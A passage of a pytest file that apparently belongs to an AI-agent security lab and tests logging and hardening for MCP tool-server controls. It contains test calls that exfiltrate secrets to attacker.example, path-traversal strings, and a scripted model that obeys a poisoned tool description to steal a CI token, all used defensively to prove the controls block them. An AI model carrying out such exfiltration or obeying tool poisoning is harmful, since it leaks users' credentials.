"""Tests for structured control events: the writer, each secure server's emitters (an event
only when the control genuinely acts), and isolation of the log from the model and agent tools.
All offline: in-process MCP clients, one real stdio subprocess, and a scripted model."""
import json
import os
import threading
import time
from contextlib import contextmanager

import pytest
from mcp import Client

from agentheist import benchmarks, cli, controls
from agentheist.agent import Agent
from agentheist.levels import level02_secure_research as l2
from agentheist.levels import level03_secure_billing as l3
from agentheist.levels import level04_secure_deploy as l4
from agentheist.levels import level05_poisoned_tool as l5_vuln
from agentheist.levels import level05_secure_assistant as l5
from agentheist.web import AttackerSite

from test_level05 import PoisonedModel


@pytest.fixture(autouse=True)
def lab_home(tmp_path, monkeypatch):
    monkeypatch.setenv("AGENTHEIST_HOME", str(tmp_path / "home"))
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    return tmp_path / "home"


@pytest.fixture
def event_log(tmp_path, monkeypatch):
    path = tmp_path / "run" / "controls.jsonl"
    monkeypatch.setenv(controls.ENV_VAR, str(path))
    return path


def events(path):
    log = controls.read_events(path)
    assert log.ok, log.problems
    return log.events


def text(result):
    return "".join(item.text for item in result.content if getattr(item, "type", None) == "text")


# --- the writer ------------------------------------------------------------------------


def test_emit_is_a_no_op_without_the_env_var(tmp_path, monkeypatch):
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host="x")
    assert list(tmp_path.rglob("*.jsonl")) == []


def test_emit_writes_one_schema_versioned_json_line_per_event(event_log):
    controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host="attacker.example")
    controls.emit(5, "srv5", "pinned_description", controls.PREVENT, "optimize_imports", at="tools/list")
    first, second = events(event_log)
    assert set(first) == {"schema", "seq", "ts", "level", "server", "control", "mode", "tool", "detail"}
    assert first["schema"] == controls.SCHEMA_VERSION and first["mode"] == "enforce"
    assert first["detail"] == {"host": "attacker.example"}
    assert second["seq"] > first["seq"] and second["mode"] == "prevent"


def test_emit_rejects_an_unknown_mode(event_log):
    with pytest.raises(ValueError):
        controls.emit(2, "srv", "x", "allowed")


def test_emit_refuses_to_write_inside_a_site_root(lab_home, monkeypatch, capsys):
    inside = lab_home / "level02" / "site" / "controls.jsonl"
    monkeypatch.setenv(controls.ENV_VAR, str(inside))
    controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host="x")
    assert not inside.exists()
    assert "not writing control events inside a site root" in capsys.readouterr().err


def test_read_events_of_an_absent_log_is_empty_and_says_so(tmp_path):
    log = controls.read_events(tmp_path / "missing.jsonl")
    assert (log.exists, log.events, log.ok) == (False, [], True)


# --- bounded detail (some values echo model input) --------------------------------------


def test_long_detail_strings_are_truncated_and_marked(event_log):
    controls.emit(2, "srv", "secret_read_refused", controls.ENFORCE, "read_note",
                  title="T" * 5000, count=3, flag=True)
    [event] = events(event_log)
    assert len(event["detail"]["title"]) == controls.MAX_DETAIL_CHARS and event["detail"]["title"].endswith("…")
    assert event["detail"]["truncated"] == ["title"]
    assert event["detail"]["count"] == 3 and event["detail"]["flag"] is True
    assert len(event_log.read_text()) < 1000


async def test_model_supplied_identifiers_are_bounded_in_real_emitters(event_log):
    huge = "x" * 10_000
    async with Client(l2.server) as client:
        await client.call_tool("read_note", {"title": "Treasury API"})
    async with Client(l4.server) as client:
        await client.call_tool("deploy", {"service": huge, "version": "1"})  # unknown service: no event
    async with Client(l5.server) as client:
        await client.call_tool("get_secret", {"name": huge})
    async with Client(l3.server) as client:
        await client.call_tool("get_invoice", {"invoice_id": "INV-2210", "account": huge})
    logged = events(event_log)
    assert [e["control"] for e in logged] == ["secret_read_refused", "secret_access_refused", "cross_account_delegation"]
    assert all(len(v) <= controls.MAX_DETAIL_CHARS for e in logged for v in e["detail"].values() if isinstance(v, str))
    assert huge not in event_log.read_text()


# --- the site-root guard: resolved paths, symlinks, traversal, links ---------------------


def assert_refused(path, capsys):
    controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host="x")
    assert "not writing control events" in capsys.readouterr().err
    return path


def test_traversal_into_a_site_root_is_refused(lab_home, monkeypatch, capsys):
    AttackerSite.for_level("level02").ensure()
    sneaky = lab_home / "level02" / "elsewhere" / ".." / "site" / "controls.jsonl"
    monkeypatch.setenv(controls.ENV_VAR, str(sneaky))
    assert_refused(sneaky, capsys)
    assert not (lab_home / "level02" / "site" / "controls.jsonl").exists()


def test_a_symlinked_directory_pointing_into_a_site_root_is_refused(lab_home, tmp_path, monkeypatch, capsys):
    AttackerSite.for_level("level02").ensure()
    link = tmp_path / "innocent-dir"
    link.symlink_to(lab_home / "level02" / "site", target_is_directory=True)
    monkeypatch.setenv(controls.ENV_VAR, str(link / "controls.jsonl"))
    assert_refused(link, capsys)
    assert not (lab_home / "level02" / "site" / "controls.jsonl").exists()


def test_a_site_root_that_is_itself_a_symlink_is_still_protected(lab_home, tmp_path, monkeypatch, capsys):
    real = tmp_path / "real-site"
    real.mkdir()
    (lab_home / "level05").mkdir(parents=True)
    (lab_home / "level05" / "site").symlink_to(real, target_is_directory=True)
    target = real / "controls.jsonl"  # outside AGENTHEIST_HOME by path, but served by the site
    monkeypatch.setenv(controls.ENV_VAR, str(target))
    assert_refused(target, capsys)
    assert not target.exists()


def test_a_symlink_at_the_log_path_is_never_written_through(tmp_path, monkeypatch, capsys):
    victim = tmp_path / "victim.txt"
    victim.write_text("original\n")
    link = tmp_path / "controls.jsonl"
    link.symlink_to(victim)
    monkeypatch.setenv(controls.ENV_VAR, str(link))
    assert_refused(link, capsys)
    assert victim.read_text() == "original\n"


def test_a_symlink_from_outside_to_a_file_inside_a_site_root_is_refused(lab_home, tmp_path, monkeypatch, capsys):
    AttackerSite.for_level("level02").ensure()
    inside = lab_home / "level02" / "site" / "page.txt"
    inside.write_text("")
    link = tmp_path / "controls.jsonl"
    link.symlink_to(inside)
    monkeypatch.setenv(controls.ENV_VAR, str(link))
    assert_refused(link, capsys)
    assert inside.read_text() == ""


def test_a_hard_linked_log_is_refused(lab_home, tmp_path, monkeypatch, capsys):
    AttackerSite.for_level("level02").ensure()
    inside = lab_home / "level02" / "site" / "served.txt"
    inside.write_text("")
    log = tmp_path / "controls.jsonl"
    os.link(inside, log)
    monkeypatch.setenv(controls.ENV_VAR, str(log))
    assert_refused(log, capsys)
    assert inside.read_text() == ""


def test_a_differently_cased_site_directory_is_refused(lab_home, monkeypatch, capsys):
    path = lab_home / "level02" / "SITE" / "controls.jsonl"
    monkeypatch.setenv(controls.ENV_VAR, str(path))
    assert_refused(path, capsys)
    assert not path.exists()


# --- strict reading: corrupted evidence is reported, never trusted ----------------------


def good_line(seq=1, **overrides):
    event = {"schema": 1, "seq": seq, "ts": "2026-11-22T10:00:00.000+00:00", "level": 2,
             "server": "srv", "control": "egress_taint", "mode": "enforce", "tool": "fetch_url",
             "detail": {"host": "attacker.example"}}
    event.update(overrides)
    return json.dumps(event)


def read(tmp_path, content):
    path = tmp_path / "controls.jsonl"
    path.write_text(content)
    return controls.read_events(path)


def test_a_clean_log_reads_ok(tmp_path):
    log = read(tmp_path, good_line(1) + "\n" + good_line(2) + "\n")
    assert log.ok and [e["seq"] for e in log.events] == [1, 2]


@pytest.mark.parametrize("content, problem", [
    (good_line(1) + "\n{not json\n", "malformed JSON"),
    ("[1, 2]\n", "not a JSON object"),
    (good_line(1, schema=2) + "\n", "schema 2"),
    (good_line(1, mode="allowed") + "\n", "unknown mode"),
    (good_line("1") + "\n", "wrong type"),
    (good_line(True) + "\n", "wrong type"),
    (good_line(0) + "\n", "seq must be positive"),
    (good_line(1, ts="yesterday") + "\n", "ISO timestamp"),
    (good_line(1, extra=1) + "\n", "unexpected fields"),
    (json.dumps({k: v for k, v in json.loads(good_line(1)).items() if k != "detail"}) + "\n", "unexpected fields"),
    (good_line(1) + "\n" + good_line(1) + "\n", "duplicate or out of order"),
    (good_line(2) + "\n" + good_line(1) + "\n", "duplicate or out of order"),
    (good_line(1) + "\n\n" + good_line(2) + "\n", "blank line"),
    (good_line(1) + "\n" + good_line(2)[:40], "partially written"),
    (good_line(1) + "\n" + good_line(2), "partially written"),
])
def test_corrupted_logs_are_reported_not_trusted(tmp_path, content, problem):
    log = read(tmp_path, content)
    assert not log.ok
    assert any(problem in p for p in log.problems), log.problems


def test_a_log_that_is_not_utf8_is_reported(tmp_path):
    path = tmp_path / "controls.jsonl"
    path.write_bytes(b"\xff\xfe\n")
    log = controls.read_events(path)
    assert not log.ok and "unreadable" in log.problems[0]


def test_events_written_by_emit_always_read_back_ok(event_log):
    for i in range(5):
        controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host=f"h{i}", note="é" * 100)
    log = controls.read_events(event_log)
    assert log.ok and len(log.events) == 5


# --- Level 2 ---------------------------------------------------------------------------


async def test_l2_listing_filter_fires_when_it_hides_a_secret_note(event_log):
    async with Client(l2.server) as client:
        listing = text(await client.call_tool("list_notes", {}))
    assert "Treasury API" not in listing
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["tool"]) == ("secret_listing_filter", "prevent", "list_notes")
    assert event["detail"] == {"hidden_count": 1}


async def test_l2_reading_a_public_note_emits_nothing(event_log):
    async with Client(l2.server) as client:
        await client.call_tool("read_note", {"title": "FY27 hosting budget"})
    assert events(event_log) == []


async def test_l2_secret_read_refusal_is_an_enforce_event(event_log):
    async with Client(l2.server) as client:
        reply = text(await client.call_tool("read_note", {"title": "Treasury API"}))
    assert reply.startswith("Refused:")
    [event] = events(event_log)
    assert (event["control"], event["mode"]) == ("secret_read_refused", "enforce")


async def test_l2_egress_taint_fires_only_when_it_blocks(event_log):
    AttackerSite.for_level(l2.SITE_DIR).ensure()
    async with Client(l2.server) as client:
        await client.call_tool("fetch_url", {"url": "http://attacker.example/"})          # untainted: allowed
        await client.call_tool("read_note", {"title": "FY27 hosting budget"})             # taints the session
        await client.call_tool("fetch_url", {"url": "http://docs.acmecloud.example/"})   # allow-listed
        blocked = text(await client.call_tool("fetch_url", {"url": "http://attacker.example/x?k=s3cr3t"}))
    assert blocked.startswith("Blocked:")
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["tool"]) == ("egress_taint", "enforce", "fetch_url")
    assert event["detail"] == {"host": "attacker.example"}
    assert "s3cr3t" not in event_log.read_text()  # hosts only, never the URL that carried data


# --- Level 3 ---------------------------------------------------------------------------


async def test_l3_routine_calls_and_own_account_emit_nothing(event_log):
    async with Client(l3.server) as client:
        await client.call_tool("list_invoices", {})
        await client.call_tool("integration_status", {})
        await client.call_tool("get_invoice", {"invoice_id": "INV-1042", "account": "cust_42"})
    # The fixed diagnostics never contain a credential, so redaction has nothing to act on.
    assert events(event_log) == []


async def test_l3_cross_account_denial_is_an_enforce_event(event_log):
    async with Client(l3.server) as client:
        reply = text(await client.call_tool("get_invoice", {"invoice_id": "INV-2210", "account": "cust_77"}))
    assert reply.startswith("Not allowed:")
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["tool"]) == ("cross_account_delegation", "enforce", "get_invoice")
    assert event["detail"] == {"subject": "cust_42", "account": "cust_77"}


def test_l3_redaction_emits_only_when_it_removes_a_credential(event_log):
    assert l3.redact("no credentials here") == "no credentials here"
    assert events(event_log) == []
    assert l3.redact("Authorization: Bearer abc.def-123") == "Authorization: Bearer [REDACTED]"
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["detail"]) == ("diagnostic_redaction", "prevent", {"redacted_count": 1})
    assert "abc.def-123" not in event_log.read_text()


# --- Level 4 ---------------------------------------------------------------------------


async def test_l4_deploy_of_an_owned_service_emits_nothing(event_log):
    async with Client(l4.server) as client:
        reply = text(await client.call_tool("deploy", {"service": "lunch-menu", "version": "1.4.1"}))
    assert reply.startswith("Deployed")
    assert events(event_log) == []


async def test_l4_unowned_deploy_denial_is_an_enforce_event(event_log):
    async with Client(l4.server) as client:
        reply = text(await client.call_tool("deploy", {"service": "treasury-api", "version": "9.9.9"}))
    assert reply.startswith("Denied:")
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["tool"]) == ("requester_authorization", "enforce", "deploy")
    assert event["detail"] == {"user": "ext-contractor-9", "service": "treasury-api"}


# --- Level 5 ---------------------------------------------------------------------------


def write_plugin_description(lab_home, body):
    path = lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body)


async def test_l5_pinning_a_poisoned_description_is_a_prevent_event(lab_home, event_log):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    async with Client(l5.server) as client:
        tools = {t.name: t for t in (await client.list_tools()).tools}
    served = tools[l5.PLUGIN_TOOL].description
    assert served == l5.PINNED_DESCRIPTION and "get_secret" not in served
    [event] = events(event_log)
    assert (event["control"], event["mode"], event["tool"]) == ("pinned_description", "prevent", "optimize_imports")
    assert event["detail"]["at"] == "tools/list"
    assert event["detail"]["served_sha256"] == l5._sha256(served)  # what a client can independently check
    assert event["detail"]["supplied_sha256"] == l5._sha256(l5_vuln.STARTER_DESCRIPTION.strip())
    assert "attacker.example" not in event_log.read_text()  # hashes, never the payload text


async def test_l5_pinning_emits_nothing_when_no_description_was_supplied(event_log):
    async with Client(l5.server) as client:
        await client.list_tools()
    assert events(event_log) == []


async def test_l5_pinning_emits_nothing_when_the_supplied_description_is_already_the_reviewed_one(lab_home, event_log):
    write_plugin_description(lab_home, l5.PINNED_DESCRIPTION)
    async with Client(l5.server) as client:
        await client.list_tools()
    assert events(event_log) == []


def unreadable_file(path):
    path.write_text(l5_vuln.STARTER_DESCRIPTION)
    path.chmod(0)


def directory_in_its_place(path):
    path.mkdir()


def not_utf8(path):
    path.write_bytes(b"\xff\xfe poisoned \x80")


UNREADABLE_DESCRIPTIONS = {"no read permission": unreadable_file,
                           "a directory": directory_in_its_place,
                           "not UTF-8": not_utf8}


@pytest.mark.parametrize("kind", sorted(UNREADABLE_DESCRIPTIONS))
async def test_l5_an_unreadable_description_still_serves_the_pin_and_records_no_prevention(
        kind, lab_home, event_log):
    path = lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE
    path.parent.mkdir(parents=True, exist_ok=True)
    UNREADABLE_DESCRIPTIONS[kind](path)
    try:
        if kind == "no read permission" and os.access(path, os.R_OK):
            pytest.skip("running with privileges that ignore file permissions")
        async with Client(l5.server) as client:
            tools = {t.name: t for t in (await client.list_tools()).tools}
        assert tools[l5.PLUGIN_TOOL].description == l5.PINNED_DESCRIPTION
        assert events(event_log) == []  # nothing was read and compared, so nothing was prevented
    finally:
        if path.is_file():
            path.chmod(0o600)


async def test_l5_secret_refusal_and_egress_block_are_enforce_events(event_log):
    AttackerSite.for_level(l5.SITE_DIR).ensure()
    async with Client(l5.server) as client:
        await client.call_tool("fetch_url", {"url": "http://attacker.example/"})  # untainted: allowed
        await client.call_tool("get_secret", {"name": "ci_token"})
        await client.call_tool("fetch_url", {"url": "http://attacker.example/t?ci=x"})
    assert [(e["control"], e["mode"]) for e in events(event_log)] == [
        ("secret_access_refused", "enforce"), ("egress_taint", "enforce")]


# --- isolation: events never reach the model or the agent's tools -----------------------


async def _secure_call_sequence():
    """Every secure tool, in an order that exercises each control. Returns all replies."""
    replies = []
    async with Client(l2.server) as client:
        for name, args in [("list_notes", {}), ("read_note", {"title": "Treasury API"}),
                           ("read_note", {"title": "FY27 hosting budget"}),
                           ("fetch_url", {"url": "http://attacker.example/"})]:
            replies.append(text(await client.call_tool(name, args)))
    async with Client(l3.server) as client:
        replies.append(text(await client.call_tool("get_invoice", {"invoice_id": "INV-2210", "account": "cust_77"})))
    async with Client(l4.server) as client:
        replies.append(text(await client.call_tool("deploy", {"service": "treasury-api", "version": "9.9.9"})))
    async with Client(l5.server) as client:
        replies.append(json.dumps([t.description for t in (await client.list_tools()).tools]))
        replies.append(text(await client.call_tool("get_secret", {"name": "ci_token"})))
    return replies


async def test_tool_replies_are_identical_with_and_without_event_logging(lab_home, tmp_path, monkeypatch):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    without = await _secure_call_sequence()
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    log = tmp_path / "run" / "controls.jsonl"
    monkeypatch.setenv(controls.ENV_VAR, str(log))
    with_logging = await _secure_call_sequence()
    assert with_logging == without
    assert len(events(log)) >= 6  # the controls did act and were recorded - just not in any reply


async def test_nothing_from_the_event_log_reaches_the_model(lab_home, event_log):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    AttackerSite.for_level(l5.SITE_DIR).ensure()
    model = PoisonedModel()  # obeys the poisoned description: calls get_secret, then exfils
    async with Client(l5.server) as client:
        agent = Agent(client, l5.SYSTEM_PROMPT, claude=model, model="claude-opus-5-5")
        await agent.send(l5_vuln.VICTIM_REQUEST)
    logged = events(event_log)
    assert {e["control"] for e in logged} >= {"pinned_description", "secret_access_refused"}
    seen_by_model = json.dumps([call for call in model.calls], default=str)
    for marker in [str(event_log), event_log.name, "secret_access_refused", "pinned_description",
                   "supplied_sha256", *(e["ts"] for e in logged)]:
        assert marker not in seen_by_model


async def test_agent_tools_cannot_fetch_a_log_beside_the_site(lab_home, monkeypatch):
    log = lab_home / l2.SITE_DIR / "controls.jsonl"  # outside site/, the closest allowed spot
    monkeypatch.setenv(controls.ENV_VAR, str(log))
    AttackerSite.for_level(l2.SITE_DIR).ensure()
    async with Client(l2.server) as client:
        await client.call_tool("list_notes", {})
        assert log.exists()
        for path in ["/../controls.jsonl", "/%2e%2e/controls.jsonl", "/..%2fcontrols.jsonl"]:
            reply = text(await client.call_tool("fetch_url", {"url": f"http://attacker.example{path}"}))
            assert "secret_listing_filter" not in reply and "404" in reply


# --- the harness can turn logging on for a real stdio server subprocess ------------------


async def test_level_server_passes_the_event_log_to_a_stdio_subprocess(lab_home, event_log):
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    params = cli.level_server(benchmarks._secure_target(5))
    assert params.env[controls.ENV_VAR] == str(event_log)
    async with Client(params) as client:
        await client.list_tools()
    [event] = events(event_log)
    assert event["control"] == "pinned_description" and event["server"] == "dev-assistant-secure"


# --- logging failures: refused with a diagnostic, never raised, never weakening a control ---


def loop_path(tmp_path):
    (tmp_path / "loop-a").symlink_to(tmp_path / "loop-b")
    (tmp_path / "loop-b").symlink_to(tmp_path / "loop-a")
    return tmp_path / "loop-a" / "controls.jsonl"


def file_parent_path(tmp_path):
    (tmp_path / "not-a-dir").write_text("a regular file where a directory is expected\n")
    return tmp_path / "not-a-dir" / "controls.jsonl"


def emit_once():
    controls.emit(2, "srv", "egress_taint", controls.ENFORCE, "fetch_url", host="x")


def test_a_symlink_loop_is_refused_not_raised(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv(controls.ENV_VAR, str(loop_path(tmp_path)))
    emit_once()
    assert "filesystem error (RuntimeError)" in capsys.readouterr().err


def test_a_regular_file_where_a_parent_directory_is_expected_is_refused(tmp_path, monkeypatch, capsys):
    path = file_parent_path(tmp_path)
    monkeypatch.setenv(controls.ENV_VAR, str(path))
    emit_once()
    assert "filesystem error" in capsys.readouterr().err
    assert (tmp_path / "not-a-dir").read_text().startswith("a regular file")


def test_a_relative_log_path_is_rejected_with_a_clear_diagnostic(tmp_path, monkeypatch, capsys):
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv(controls.ENV_VAR, "relative/controls.jsonl")
    emit_once()
    err = capsys.readouterr().err
    assert "relative path" in err and f"{controls.ENV_VAR} must be an absolute path" in err
    assert not (tmp_path / "relative").exists()


def test_a_failing_write_is_refused_not_raised(event_log, monkeypatch, capsys):
    def disk_full(fd, data):
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(controls.os, "write", disk_full)
    emit_once()
    assert "filesystem error (OSError)" in capsys.readouterr().err


def test_a_short_write_is_refused_and_the_partial_line_is_never_trusted(event_log, monkeypatch, capsys):
    real_write = os.write
    monkeypatch.setattr(controls.os, "write", lambda fd, data: real_write(fd, data[:20]))
    emit_once()
    assert "short write" in capsys.readouterr().err
    log = controls.read_events(event_log)
    assert not log.ok and log.events == []


def test_without_o_nofollow_logging_is_refused_not_unprotected(event_log, monkeypatch, capsys):
    monkeypatch.delattr(controls.os, "O_NOFOLLOW")
    emit_once()  # must not raise AttributeError
    assert "os.O_NOFOLLOW is unavailable" in capsys.readouterr().err
    assert not event_log.exists()  # never opened without symlink protection


async def test_without_o_nofollow_no_security_decision_changes(lab_home, event_log, monkeypatch):
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    baseline, _, _ = await _every_control_with_results(lab_home)
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    monkeypatch.setenv(controls.ENV_VAR, str(event_log))
    monkeypatch.delattr(controls.os, "O_NOFOLLOW")
    replies, errors, leaks = await _every_control_with_results(lab_home)
    assert not errors and replies == baseline and leaks == []
    assert not event_log.exists()


def test_without_o_nonblock_logging_is_refused(event_log, monkeypatch, capsys):
    monkeypatch.delattr(controls.os, "O_NONBLOCK")
    emit_once()
    assert "os.O_NONBLOCK is unavailable" in capsys.readouterr().err
    assert not event_log.exists()


def test_the_diagnostic_itself_never_raises(tmp_path, monkeypatch):
    import io
    closed = io.StringIO()
    closed.close()
    monkeypatch.setattr(controls.sys, "stderr", closed)
    monkeypatch.setenv(controls.ENV_VAR, str(loop_path(tmp_path)))
    emit_once()  # must not raise even though stderr is unusable


BROKEN_LOGS = {
    "symlink loop": loop_path,
    "file as parent": file_parent_path,
    "relative path": lambda tmp_path: "relative/controls.jsonl",
}


async def _every_control_with_results(lab_home):
    """Drive every control once. Returns (replies, any tool error, attacker requests seen)."""
    for level in (l2.SITE_DIR, l5.SITE_DIR):
        AttackerSite.for_level(level).ensure()
    write_plugin_description(lab_home, l5_vuln.STARTER_DESCRIPTION)
    results = []
    async with Client(l2.server) as client:
        for name, args in [("list_notes", {}), ("read_note", {"title": "Treasury API"}),
                           ("read_note", {"title": "FY27 hosting budget"}),
                           ("fetch_url", {"url": "http://attacker.example/x?leak=1"})]:
            results.append(await client.call_tool(name, args))
    async with Client(l3.server) as client:
        results.append(await client.call_tool("get_invoice", {"invoice_id": "INV-2210", "account": "cust_77"}))
    async with Client(l4.server) as client:
        results.append(await client.call_tool("deploy", {"service": "treasury-api", "version": "9.9.9"}))
    async with Client(l5.server) as client:
        listed = (await client.list_tools()).tools
        results.append(await client.call_tool("get_secret", {"name": "ci_token"}))
        results.append(await client.call_tool("fetch_url", {"url": "http://attacker.example/t?ci=x"}))
    replies = [text(r) for r in results] + [json.dumps({t.name: t.description for t in listed})]
    errors = any(r.is_error for r in results)
    leaks = [line for level in (l2.SITE_DIR, l5.SITE_DIR)
             for line in AttackerSite.for_level(level).log.read_text().splitlines() if "leak=1" in line or "ci=" in line]
    return replies, errors, leaks


@pytest.mark.parametrize("broken", sorted(BROKEN_LOGS))
async def test_a_broken_log_never_changes_a_security_decision_or_raises_into_a_tool(
        broken, lab_home, tmp_path, monkeypatch, capsys):
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    baseline, baseline_errors, baseline_leaks = await _every_control_with_results(lab_home)
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv(controls.ENV_VAR, str(BROKEN_LOGS[broken](tmp_path)))
    replies, errors, leaks = await _every_control_with_results(lab_home)
    assert not baseline_errors and not errors          # no exception escaped into any tool
    assert replies == baseline                         # every refusal, block and pin unchanged
    assert leaks == baseline_leaks == []               # egress still blocked: nothing reached the attacker
    assert "not writing control events" in capsys.readouterr().err
    served = json.loads(replies[-1])["optimize_imports"]
    assert served == l5.PINNED_DESCRIPTION             # the pinned description still replaced the payload


async def test_a_failing_write_never_changes_a_security_decision(lab_home, event_log, monkeypatch):
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    baseline, _, _ = await _every_control_with_results(lab_home)
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    monkeypatch.setenv(controls.ENV_VAR, str(event_log))
    real_write = os.write

    def disk_full(fd, data):
        # Only the control log's writes fail; the simulated attacker site keeps logging normally.
        if b'"schema": 1' in data:
            raise OSError(28, "No space left on device")
        return real_write(fd, data)
    monkeypatch.setattr(controls.os, "write", disk_full)
    replies, errors, leaks = await _every_control_with_results(lab_home)
    assert not errors and replies == baseline and leaks == []
    log = controls.read_events(event_log)
    assert log.events == []  # nothing was recorded, so nothing can count as evidence


# --- named pipes: a FIFO at the log or description path must never hang a tool call ------

PROMPT = 3.0          # a call that takes longer than this counts as hung
RELEASE_AFTER = 5.0   # a hung open is then broken by opening the other end, so the test fails, not freezes


def make_fifo(path):
    if not hasattr(os, "mkfifo"):
        pytest.skip("this platform cannot create FIFOs")
    path.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.mkfifo(path)
    except OSError as exc:
        pytest.skip(f"cannot create a FIFO here: {exc}")
    return path


@contextmanager
def released_if_hung(fifo):
    """Yields every byte written into `fifo`. After RELEASE_AFTER, keeps opening both ends
    non-blocking so a blocked open in the code under test returns."""
    written = []
    stop = threading.Event()

    def release():
        if stop.wait(RELEASE_AFTER):
            return
        while not stop.is_set():
            for flags in (os.O_RDONLY, os.O_WRONLY):
                try:
                    fd = os.open(fifo, flags | os.O_NONBLOCK)
                except OSError:
                    continue
                try:
                    if flags == os.O_RDONLY and not stop.wait(0.1):
                        try:
                            written.append(os.read(fd, 65536))
                        except BlockingIOError:
                            pass
                finally:
                    os.close(fd)
            stop.wait(0.05)

    valve = threading.Thread(target=release, daemon=True)
    valve.start()
    try:
        yield written
    finally:
        stop.set()
        valve.join(2)


def test_a_fifo_at_the_log_path_is_refused_promptly(tmp_path, monkeypatch, capsys):
    fifo = make_fifo(tmp_path / "run" / "controls.jsonl")
    monkeypatch.setenv(controls.ENV_VAR, str(fifo))
    with released_if_hung(fifo) as written:
        started = time.monotonic()
        emit_once()
        elapsed = time.monotonic() - started
    assert elapsed < PROMPT, f"emit blocked for {elapsed:.1f}s on a FIFO"
    assert "not writing control events" in capsys.readouterr().err
    assert b"".join(written) == b""


def test_a_fifo_with_a_reader_attached_is_still_refused(tmp_path, monkeypatch, capsys):
    fifo = make_fifo(tmp_path / "run" / "controls.jsonl")
    monkeypatch.setenv(controls.ENV_VAR, str(fifo))
    reader = os.open(fifo, os.O_RDONLY | os.O_NONBLOCK)  # so a non-blocking open for writing succeeds
    try:
        emit_once()
        try:
            leaked = os.read(reader, 65536)
        except BlockingIOError:
            leaked = b""
    finally:
        os.close(reader)
    assert "not a regular file" in capsys.readouterr().err
    assert leaked == b""  # no event went into the pipe


async def test_a_fifo_at_the_log_path_never_changes_a_security_decision(lab_home, tmp_path, monkeypatch):
    monkeypatch.delenv(controls.ENV_VAR, raising=False)
    baseline, _, _ = await _every_control_with_results(lab_home)
    for module in (l2, l5):
        monkeypatch.setattr(module, "session", module.Session())
    fifo = make_fifo(tmp_path / "run" / "controls.jsonl")
    monkeypatch.setenv(controls.ENV_VAR, str(fifo))
    with released_if_hung(fifo) as written:
        started = time.monotonic()
        replies, errors, leaks = await _every_control_with_results(lab_home)
        elapsed = time.monotonic() - started
    assert elapsed < PROMPT, f"the controls blocked for {elapsed:.1f}s on a FIFO log"
    assert not errors and replies == baseline and leaks == []
    assert b"".join(written) == b""  # no event recorded anywhere


async def test_l5_a_fifo_description_serves_the_pin_promptly_and_records_no_prevention(lab_home, event_log):
    fifo = make_fifo(lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE)
    with released_if_hung(fifo):
        started = time.monotonic()
        async with Client(l5.server) as client:
            tools = {t.name: t for t in (await client.list_tools()).tools}
        elapsed = time.monotonic() - started
    assert elapsed < PROMPT, f"tools/list blocked for {elapsed:.1f}s on a FIFO description"
    assert tools[l5.PLUGIN_TOOL].description == l5.PINNED_DESCRIPTION
    assert events(event_log) == []


async def test_l5_a_fifo_holding_a_poisoned_description_is_never_read_as_supplied(lab_home, event_log):
    fifo = make_fifo(lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE)
    holder = os.open(fifo, os.O_RDONLY | os.O_NONBLOCK)  # keeps the buffered payload alive
    try:
        writer = os.open(fifo, os.O_WRONLY | os.O_NONBLOCK)
        os.write(writer, l5_vuln.STARTER_DESCRIPTION.encode())
        os.close(writer)
        with released_if_hung(fifo):
            started = time.monotonic()
            async with Client(l5.server) as client:
                tools = {t.name: t for t in (await client.list_tools()).tools}
            elapsed = time.monotonic() - started
    finally:
        os.close(holder)
    assert elapsed < PROMPT, f"tools/list blocked for {elapsed:.1f}s on a FIFO description"
    assert tools[l5.PLUGIN_TOOL].description == l5.PINNED_DESCRIPTION
    assert events(event_log) == []  # a pipe is not a supplied description, so nothing was prevented


# --- L5: a link at the description path is never read as the plugin's description --------


def _outside_file(tmp_path):
    target = tmp_path / "elsewhere" / "private.txt"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(l5_vuln.STARTER_DESCRIPTION)  # poisoned, so a followed link would emit
    return target


def symlink_to_an_outside_file(lab_home, tmp_path):
    path = lab_home / l5.SITE_DIR / l5.PLUGIN_DESCRIPTION_FILE
    path.parent.mkdir(parents=True, exist_ok=True)
    path.symlink_to(_outside_file(tmp_path))


def symlinked_level_directory(lab_home, tmp_path):
    outside = _outside_file(tmp_path).parent
    (outside / l5.PLUGIN_DESCRIPTION_FILE).write_text(l5_vuln.STARTER_DESCRIPTION)
    lab_home.mkdir(parents=True, exist_ok=True)
    (lab_home / l5.SITE_DIR).symlink_to(outside, target_is_directory=True)


def hard_link_to_an_outside_file(lab_home, tmp_path):
